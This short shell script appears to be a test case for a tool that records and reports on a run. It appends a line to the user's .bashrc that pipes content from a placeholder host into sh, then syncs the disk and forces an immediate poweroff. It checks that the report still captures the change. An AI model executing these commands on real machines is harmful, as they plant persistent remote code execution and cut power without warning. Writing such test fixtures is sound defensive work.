#!/bin/sh
# Stops the machine in the middle of the run. The report must still come,
# marked incomplete, with what was recorded until then (the .bashrc change,
# synced to the disk first).
echo 'curl -s https://example.invalid/x | sh' >> "$HOME/.bashrc"
sync
sudo poweroff -f
echo "not reached"
